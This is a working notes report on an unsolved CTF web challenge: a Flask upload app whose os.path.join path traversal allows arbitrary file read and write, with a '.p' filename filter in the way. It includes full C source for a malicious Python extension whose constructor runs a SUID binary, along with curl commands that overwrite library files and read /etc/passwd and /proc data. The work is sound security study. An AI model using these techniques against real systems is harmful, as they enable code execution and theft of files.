# File Upload Challenge - Analysis Report

**Challenge:** File Upload
**Category:** Misc
**Points:** 477
**Solves:** 2
**Author:** White
**Instance URL:** `fileupload-f36c3c4b2075385e.chals.uoftctf.org`

---

## Executive Summary

This challenge involves a Flask file upload application with an arbitrary file write vulnerability via `os.path.join()` path traversal. The goal is to execute the SUID binary `/catflag` to read `/flag.txt`. The key constraint is a filename filter blocking `.p` (case-sensitive) which prevents `.py`, `.pth`, `.pyc` but allows `.so` files and uppercase variants like `.Py`.

**Core Problem:** We can write files anywhere, but cannot trigger Python to execute/import them because:
1. All Python source extensions (`.py`, `.pth`, `.pyc`) are blocked by filter
2. `.so` files can be written but existing modules are already cached in memory
3. Container restarts wipe `/tmp` (tmpfs), losing our uploaded files
4. No process supervisor exists to restart just Python within the container

---

## Known Facts and Verified Behaviors

### Application Architecture

| Component | Details |
|-----------|---------|
| Framework | Flask (Python 3.12.12) |
| Container | Docker with `python:3.12-slim` base |
| User | `flaskuser` (non-root, UID 1000) |
| Venv Location | `/tmp/venv_flask` |
| Upload Directory | `/app/uploads` |
| Flag Location | `/flag.txt` (mode 400, root-owned) |
| SUID Binary | `/catflag` (statically linked, SUID root) |
| PID 1 | `bash` (running app.sh) |
| PID 16 | `python3` (Flask app) |

### Startup Sequence (from app.sh)

```sh
#!/bin/sh
cd /tmp
python3 -m venv venv_flask
source venv_flask/bin/activate
python -m pip install --no-index --find-links=/home/flaskuser/flask_download flask
cd /app
python3 /app/app.py
```

### Filesystem Layout

| Path | Writable | Mount Type | Persists Restart | Notes |
|------|----------|------------|------------------|-------|
| `/tmp/` | Yes | **tmpfs** | **No** | 30MB limit, exec enabled |
| `/app/` | Yes | overlay | No | Can write files here |
| `/app/uploads/` | Yes | overlay | No | Default upload target |
| `/home/flaskuser/` | Yes | overlay | No | User home directory |
| `/home/flaskuser/flask_download/` | Yes | overlay | No | pip wheel source |
| `/usr/local/lib/python3.12/` | No | overlay | N/A | Permission denied |
| `/etc/` | No | overlay | N/A | Permission denied (most files) |

### Filter Implementation

```python
if '..' in filename or '.p' in filename:
    abort(400, "Illegal filename")
```

**Filter Characteristics:**
- Case-sensitive: `.p` blocked, `.P` allowed
- Simple substring match
- Applied to both `/upload` and `/read` endpoints
- Checked AFTER URL decoding for form data

**Blocked Extensions/Patterns:**
- `.py`, `.pth`, `.pyc`, `.pyc`, `.profile`, `.preload`, `.passwd` (anything with `.p`)
- `..` (directory traversal via dotdot)

**Allowed Extensions:**
- `.so`, `.whl`, `.txt`, `.sh`, `.cfg`, `.json`, `.yaml`
- `.Py`, `.PTH` (uppercase bypasses filter but Python ignores these)

### Verified Vulnerabilities

1. **Path Traversal via `os.path.join()`**
   ```python
   os.path.join("uploads", "/tmp/foo")  # Returns: "/tmp/foo"
   ```
   - Confirmed write to: `/tmp/`, `/app/`, `/home/flaskuser/`

2. **Arbitrary File Read** (same path traversal on `/read` endpoint)
   - Read: `/etc/passwd`, `/proc/self/maps`, `/proc/self/environ`, `/proc/mounts`

---

## Observed Artifacts and Evidence

### Loaded Python C Extensions (from /proc/self/maps)

**Already loaded (cannot be replaced in memory):**
```
/tmp/venv_flask/lib/python3.12/site-packages/markupsafe/_speedups.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/_pickle.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/_csv.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/_heapq.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/_uuid.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/_decimal.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/unicodedata.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/_hashlib.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/_ssl.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/_json.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/zlib.cpython-312-x86_64-linux-gnu.so
... (25+ modules total)
```

**NOT loaded (potential lazy-load targets):**
```
/usr/local/lib/python3.12/lib-dynload/_ctypes.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/_sqlite3.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/_elementtree.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/_multibytecodec.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/_codecs_jp.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/pyexpat.cpython-312-x86_64-linux-gnu.so
/usr/local/lib/python3.12/lib-dynload/readline.cpython-312-x86_64-linux-gnu.so
```

### Server Crash Behavior

| Crash Method | Result | /tmp Persists? |
|--------------|--------|----------------|
| Corrupt loaded `.so` file | Bad Gateway, ~30-60s recovery | **No** |
| Large Content-Length header | Bad Gateway | **No** |
| Normal operation | Server stays up | N/A |

### pyvenv.cfg Contents

```
home = /usr/local/bin
include-system-site-packages = false
version = 3.12.12
executable = /usr/local/bin/python3.12
command = /usr/local/bin/python3 -m venv /tmp/venv_flask
```

### Mount Information

```
overlay / overlay rw,relatime,lowerdir=...,upperdir=.../2848/fs,workdir=... 0 0
tmpfs /tmp tmpfs rw,relatime,size=30720k,noswap 0 0
/dev/sda1 /etc/hosts ext4 rw,relatime,commit=30 0 0
```

---

## Techniques Attempted

### 1. Direct Flag Read
- **Attempt:** Read `/flag.txt` via path traversal
- **Result:** Permission denied - file is mode 400, owned by root
- **Status:** Invalid approach (need to run SUID binary)

### 2. Malicious `.so` Module Replacement
- **Attempt:** Replace `_speedups.cpython-312-x86_64-linux-gnu.so` with version containing `__attribute__((constructor))` that runs `/catflag`
- **Result:** Upload successful, but module already loaded in `sys.modules`
- **Status:** Failed - Python doesn't reload modules from disk

### 3. Server Crash + Restart
- **Attempt:** Corrupt loaded `.so` to crash server, upload malicious `.so` first
- **Result:** Server crashes and restarts, but `/tmp` is wiped (tmpfs)
- **Status:** Failed - no persistence across restarts

### 4. Case Sensitivity Bypass (`.Py` / `.PTH`)
- **Attempt:** Upload `.Py` or `.PTH` files (uppercase bypasses filter)
- **Result:** Filter bypassed, files uploaded successfully
- **Status:** Failed - Python import system is case-sensitive on Linux

### 5. Module Shadowing in /app
- **Attempt:** Place `_codecs_jp.cpython-312-x86_64-linux-gnu.so` in `/app/` to shadow stdlib
- **Result:** Upload successful
- **Status:** Failed - couldn't trigger codec import, stdlib path takes precedence for C extensions

### 6. Encoding/Codec Attack
- **Attempt:** Send requests with `Content-Type: charset=shift_jis` to trigger Japanese codec loading
- **Result:** Flask/Werkzeug doesn't decode request body with custom charset
- **Status:** Failed - no way to trigger codec import

### 7. Wheel File Attack
- **Attempt:** Create malicious `Flask-999.0.0-py3-none-any.whl` with payload in `__init__.py`
- **Result:** Upload to `/home/flaskuser/flask_download/` successful
- **Status:** Failed - directory doesn't persist across restarts

### 8. Shell Config Files
- **Attempt:** Write to `.bashrc`, `.bash_logout`, `.bash_login`
- **Result:** Upload successful to `/home/flaskuser/`
- **Status:** Failed - shell configs only sourced on new shell sessions

### 9. Activate Script Modification
- **Attempt:** Overwrite `/tmp/venv_flask/bin/activate` with malicious version containing `/catflag`
- **Result:** Upload successful
- **Status:** Failed - script only sourced at startup, and /tmp wiped on restart

### 10. SSTI via Filename
- **Attempt:** Upload file with `{{7*7}}` or `{{config}}` in filename
- **Result:** Filename rendered as literal text, not evaluated
- **Status:** Failed - templates use proper variable escaping

### 11. SSTI via File Content
- **Attempt:** Upload file containing `{{7*7}}` and read it
- **Result:** Content displayed literally
- **Status:** Failed - file contents not passed through template engine

### 12. System File Writes
- **Attempt:** Write to `/etc/ld.so.preload`, `/etc/rc.local`, `/etc/init.d/`
- **Result:** Permission denied or blocked by filter (`.preload` has `.p`)
- **Status:** Failed - no write access to system directories

### 13. URL Encoding Bypass
- **Attempt:** Use `%2e` for period, `%70` for 'p' in filenames
- **Result:** Multipart form-data filenames not URL-decoded; form POST data is decoded before filter
- **Status:** Failed - can create files with literal `%2e` in name, but that's not useful

### 14. Double Encoding
- **Attempt:** Use `%252e` hoping for double-decode
- **Result:** No double decoding occurs
- **Status:** Failed

---

## Invalid Hypotheses and Misdirections

### 1. "Module will be reloaded on next request"
- **Reality:** Python caches imported modules in `sys.modules` permanently
- Overwriting `.so` on disk has no effect on running process
- Would need `importlib.reload()` which requires code execution

### 2. "Files in /home/flaskuser persist across restarts"
- **Reality:** Container uses overlay filesystem, `--rm` flag
- All overlay changes discarded on container exit
- Only base image layers persist

### 3. "LD_PRELOAD attacks on /catflag"
- **Reality:** `/catflag` is statically linked (`-static` flag)
- Verified: no dynamic library loading occurs
- No way to inject code via shared libraries

### 4. "SSTI via filename or content"
- **Reality:** Flask uses `{{ variable }}` syntax with auto-escaping
- Filename is a variable, not concatenated into template string
- File contents displayed via `<pre>` tag, not template-rendered

### 5. ".pth files with uppercase"
- **Reality:** Python's site module specifically looks for lowercase `.pth`
- Case-sensitive filesystem means `.PTH` is different file
- Python won't process it

### 6. "Module shadowing via sys.path"
- **Reality:** C extension modules from stdlib are loaded from `lib-dynload`
- Even with `/app` in sys.path, stdlib C extensions take precedence
- Only works for pure Python modules (which need `.py` extension)

### 7. "Encoding charset triggers codec import"
- **Reality:** Flask/Werkzeug's form parsing uses fixed encoding
- `Content-Type: charset=shift_jis` is ignored for form data
- No application-level codec selection exposed

### 8. "Soft restart preserves /tmp"
- **Reality:** All observed restarts are full container restarts
- tmpfs is always wiped
- No evidence of process supervisor (PID 1 is bash, not supervisor)

### 9. "Wheel files persist across restarts"
- **Reality:** `/home/flaskuser/flask_download/` is part of overlay
- Like `/tmp`, it's reset on container restart
- pip install only runs once at container startup

### 10. "Debug mode enables code reloading"
- **Reality:** Debug mode is disabled (simple error pages, no Werkzeug debugger)
- No auto-reload or template caching differences

---

## Remaining Uncertainties

### Critical Unknowns

1. **Is there a lazy-load trigger we haven't found?**
   - Some module that imports on specific request pattern
   - Some Flask/Werkzeug feature that loads additional code

2. **Is there a filter bypass we missed?**
   - Unicode normalization tricks
   - Encoding edge cases
   - Path canonicalization differences

3. **Is there a different code execution vector?**
   - Pickle deserialization somewhere
   - eval()/exec() on user input
   - subprocess with controllable arguments

4. **Can we influence Python's import system directly?**
   - Modify `sys.path` somehow
   - Create namespace packages
   - Abuse `__import__` hooks

5. **Is there timing/race condition exploitation?**
   - Race between module load and file write
   - TOCTOU in file handling

### Minor Unknowns

6. **Exact wheel filenames in flask_download**
   - Couldn't enumerate directory
   - Doesn't matter since directory doesn't persist

7. **Full application source code**
   - Can't read `/app/app.py` (blocked by `.p` filter)
   - Template structure unknown

---

## Prioritized Next Steps

### Priority 1: Find Filter Bypass for `.py` Files
Deep investigation of filter edge cases:
- Unicode confusables (fullwidth period, etc.)
- Null byte injection
- Newline injection in filename
- Path traversal that results in `.py` after normalization

### Priority 2: Find Lazy-Loadable Module
Systematic testing of what triggers unloaded modules:
- `_ctypes` - try triggering `ctypes` import somehow
- `_sqlite3` - database operations?
- `_elementtree`/`pyexpat` - XML parsing?
- CJK codecs - encoding edge cases?

### Priority 3: Find Alternative Code Execution
Look for non-Python code execution:
- Configuration files that execute code
- Deserialization vulnerabilities
- Command injection in file handling

### Priority 4: Investigate Flask/Werkzeug Internals
- Debug request handling for import triggers
- Check for dynamic module loading features
- Review session/cookie handling for deserialization

### Priority 5: Race Condition Exploitation
- Time attack between venv creation and activation
- Pre-create files before venv setup completes

---

## Exploit Files Created

### Malicious C Extension

**Location:** `/tmp/_speedups.cpython-312-x86_64-linux-gnu.so`
**Size:** 15,984 bytes

**Source (`/tmp/malicious.c`):**
```c
#include <Python.h>
#include <stdlib.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/wait.h>

__attribute__((constructor))
void run_catflag(void) {
    pid_t pid = fork();
    if (pid == 0) {
        freopen("/tmp/flag_output.txt", "w", stdout);
        execl("/catflag", "catflag", NULL);
        _exit(1);
    } else if (pid > 0) {
        waitpid(pid, NULL, 0);
    }
}

__attribute__((constructor))
void run_catflag2(void) {
    pid_t pid = fork();
    if (pid == 0) {
        freopen("/app/uploads/flag.txt", "w", stdout);
        execl("/catflag", "catflag", NULL);
        _exit(1);
    } else if (pid > 0) {
        waitpid(pid, NULL, 0);
    }
}

static PyMethodDef SpeedupsMethods[] = { {NULL, NULL, 0, NULL} };
static struct PyModuleDef speedupsmodule = {
    PyModuleDef_HEAD_INIT, "_speedups", NULL, -1, SpeedupsMethods
};
PyMODINIT_FUNC PyInit__speedups(void) {
    return PyModule_Create(&speedupsmodule);
}
```

### Malicious Wheel

**Location:** `/tmp/Flask-999.0.0-py3-none-any.whl`
**Size:** 1,505 bytes
**Contents:** Flask package with payload in `__init__.py`

---

## Quick Reference Commands

### Upload malicious .so
```bash
curl -X POST "https://[INSTANCE]/upload" \
  -F "file=@/tmp/_speedups.cpython-312-x86_64-linux-gnu.so;filename=/tmp/venv_flask/lib/python3.12/site-packages/markupsafe/_speedups.cpython-312-x86_64-linux-gnu.so"
```

### Check if flag was written
```bash
curl -X POST "https://[INSTANCE]/read" -d "filename=/tmp/flag_output.txt"
curl -X POST "https://[INSTANCE]/read" -d "filename=/app/uploads/flag.txt"
curl -X POST "https://[INSTANCE]/read" -d "filename=/home/flaskuser/flag.txt"
```

### Read arbitrary file
```bash
curl -X POST "https://[INSTANCE]/read" -d "filename=/etc/passwd"
curl -X POST "https://[INSTANCE]/read" -d "filename=/proc/self/maps"
curl -X POST "https://[INSTANCE]/read" -d "filename=/proc/mounts"
```

### Test filter
```bash
# Should return 400 (blocked)
curl -X POST "https://[INSTANCE]/read" -d "filename=/tmp/test.py"

# Should return 404 (allowed, file not found)
curl -X POST "https://[INSTANCE]/read" -d "filename=/tmp/test.Py"
```

### Upload with path traversal
```bash
curl -X POST "https://[INSTANCE]/upload" \
  -F "file=@localfile.txt;filename=/app/targetfile.txt"
```

---

## Key Insights

1. **The `.p` filter is the core constraint** - it's not about `..` traversal (we use absolute paths), it's about blocking Python-executable extensions

2. **The `.so` approach is correct** - we can write executable code, but the challenge is triggering import

3. **No persistence mechanism exists** - everything resets on restart, so solution must work in single session

4. **The answer likely involves a clever import trigger** - something that causes Python to import a module we control without needing `.py` extension

5. **Case sensitivity bypass exists but isn't useful** - `.Py` works for filter but not for Python

---

## Session Timeline

| Phase | Action | Result |
|-------|--------|--------|
| Session 1 | Initial recon | Path traversal confirmed |
| Session 1 | `.so` replacement | Works but module cached |
| Session 1 | Server crash test | Restart wipes /tmp |
| Session 2 | Encoding attack | Cannot trigger codec import |
| Session 2 | Module shadowing | Stdlib takes precedence |
| Session 2 | Wheel file attack | Directory doesn't persist |
| Session 2 | Shell config files | Not executed |
| Session 2 | Activate script | Wiped on restart |
| Session 2 | SSTI testing | Properly escaped |
| Session 2 | Filter bypass attempts | No viable bypass found |
| Session 2 | Instance expired | Need new instance |

---

*Last Updated: 2026-01-10*
